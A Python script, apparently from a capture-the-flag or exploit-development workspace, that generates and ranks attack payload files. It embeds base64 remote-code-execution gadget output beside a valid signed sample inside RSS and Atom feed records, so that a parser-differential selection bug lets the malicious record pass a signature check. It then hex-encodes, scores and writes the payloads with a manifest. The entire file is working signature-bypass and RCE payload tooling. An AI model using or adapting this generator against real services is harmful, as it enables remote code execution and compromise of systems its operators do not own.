#!/usr/bin/env python3
"""Build a compact queue for RSS/Atom feed inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-feed-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def esc(value: bytes) -> bytes:
    return value.replace(b"&", b"&amp;").replace(b"<", b"&lt;").replace(b">", b"&gt;").replace(b'"', b"&quot;")


def elem(name: bytes, value: bytes, mode: str) -> bytes:
    if mode == "cdata":
        return b"<" + name + b"><![CDATA[" + value + b"]]></" + name + b">"
    return b"<" + name + b">" + esc(value) + b"</" + name + b">"


def kv_text(fields: list[tuple[bytes, bytes]]) -> bytes:
    return b"\n".join(name + b"=" + value for name, value in fields)


def item(name: bytes, fields: list[tuple[bytes, bytes]], mode: str, active: bytes | None = None) -> bytes:
    if mode == "attrs":
        attrs = b" ".join(name_ + b'="' + esc(value) + b'"' for name_, value in fields)
        active_attr = b"" if active is None else b' active="' + esc(active) + b'"'
        return b"<item><guid>" + name + b"</guid><cucumber " + attrs + active_attr + b"/></item>"
    if mode == "content_text":
        body = elem(b"description", kv_text(fields), "text")
        active_body = b"" if active is None else elem(b"active", active, "text")
        return b"<item><guid>" + name + b"</guid>" + body + active_body + b"</item>"
    active_body = b"" if active is None else elem(b"active", active, mode)
    return b"<item><guid>" + name + b"</guid>" + b"".join(elem(field, value, mode) for field, value in fields) + active_body + b"</item>"


def entry(name: bytes, fields: list[tuple[bytes, bytes]], mode: str, active: bytes | None = None) -> bytes:
    if mode == "attrs":
        attrs = b" ".join(name_ + b'="' + esc(value) + b'"' for name_, value in fields)
        active_attr = b"" if active is None else b' active="' + esc(active) + b'"'
        return b"<entry><id>" + name + b"</id><content type=\"application/x-cucumber\" " + attrs + active_attr + b"/></entry>"
    if mode == "content_text":
        body = elem(b"content", kv_text(fields), "text")
        active_body = b"" if active is None else elem(b"category", active, "text")
        return b"<entry><id>" + name + b"</id>" + body + active_body + b"</entry>"
    active_body = b"" if active is None else elem(b"category", active, mode)
    return b"<entry><id>" + name + b"</id>" + b"".join(elem(field, value, mode) for field, value in fields) + active_body + b"</entry>"


def rss(parts: list[bytes], active: bytes | None = None) -> bytes:
    active_node = b"" if active is None else elem(b"active", active, "text")
    return b'<?xml version="1.0"?><rss version="2.0"><channel><title>cucumber</title>' + b"".join(parts) + active_node + b"</channel></rss>"


def atom(parts: list[bytes], active: bytes | None = None) -> bytes:
    active_node = b"" if active is None else b'<link rel="active" href="#' + esc(active) + b'"/>'
    return b'<?xml version="1.0"?><feed xmlns="http://www.w3.org/2005/Atom"><title>cucumber</title>' + b"".join(parts) + active_node + b"</feed>"


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if value_mode in {"attrs", "cdata"}:
        value += 12
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_mode:{rec.get('value_mode')}",
        f"feed_kind:{rec.get('feed_kind')}",
        f"feed_shape:{rec.get('feed_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    modes = ["elements", "attrs", "cdata", "content_text"]
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for mode in modes:
            valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
            rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
            rows.extend(
                [
                    ("rss_items_valid_then_rce", fieldset, mode, "rss", "items", rss([item(b"current", valid_fields, mode), item(b"next", rce_fields, mode)], b"next")),
                    ("rss_items_rce_then_valid", fieldset, mode, "rss", "items", rss([item(b"next", rce_fields, mode), item(b"current", valid_fields, mode)], b"current")),
                    ("rss_duplicate_item_valid_then_rce", fieldset, mode, "rss", "duplicate_item", rss([item(b"save", [*valid_fields, *rce_fields], mode, b"next")])),
                    ("atom_entries_valid_then_rce", fieldset, mode, "atom", "entries", atom([entry(b"current", valid_fields, mode), entry(b"next", rce_fields, mode)], b"next")),
                    ("atom_entries_rce_then_valid", fieldset, mode, "atom", "entries", atom([entry(b"next", rce_fields, mode), entry(b"current", valid_fields, mode)], b"current")),
                    ("atom_duplicate_entry_valid_then_rce", fieldset, mode, "atom", "duplicate_entry", atom([entry(b"save", [*valid_fields, *rce_fields], mode, b"next")])),
                    (
                        "feed_index_one",
                        fieldset,
                        mode,
                        "mixed",
                        "indexed",
                        rss([item(b"0", [(b"index", b"0"), *valid_fields], mode), item(b"1", [(b"index", b"1"), *rce_fields], mode)], b"1"),
                    ),
                ]
            )

    for mode in modes:
        valid_field = [(b"inner", valid_inner)]
        rce_field = [(b"inner", rce_inner)]
        rows.extend(
            [
                ("rss_full_inner_active_next", "inner", mode, "rss", "items", rss([item(b"current", valid_field, mode), item(b"next", rce_field, mode)], b"next")),
                ("rss_full_inner_duplicate_valid_then_rce", "inner", mode, "rss", "duplicate_item", rss([item(b"inner", [*valid_field, *rce_field], mode, b"next")])),
                ("atom_full_inner_active_next", "inner", mode, "atom", "entries", atom([entry(b"current", valid_field, mode), entry(b"next", rce_field, mode)], b"next")),
                ("atom_full_inner_duplicate_valid_then_rce", "inner", mode, "atom", "duplicate_entry", atom([entry(b"inner", [*valid_field, *rce_field], mode, b"next")])),
                (
                    "feed_full_inner_index_one",
                    "inner",
                    mode,
                    "mixed",
                    "indexed",
                    atom([entry(b"0", [(b"index", b"0"), *valid_field], mode), entry(b"1", [(b"index", b"1"), *rce_field], mode)], b"1"),
                ),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, feed_kind, feed_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_feed_{pattern_name}_{fieldset}_{value_mode}_{feed_kind}_{feed_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_feed",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "feed_kind": feed_kind,
                    "feed_shape": feed_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in RSS/Atom feed records to target feed parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_feed_rank"] = idx
        rec["inner_feed_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "feed_kinds": {}, "feed_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("feed_kinds", str(rec.get("feed_kind"))),
            ("feed_shapes", str(rec.get("feed_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
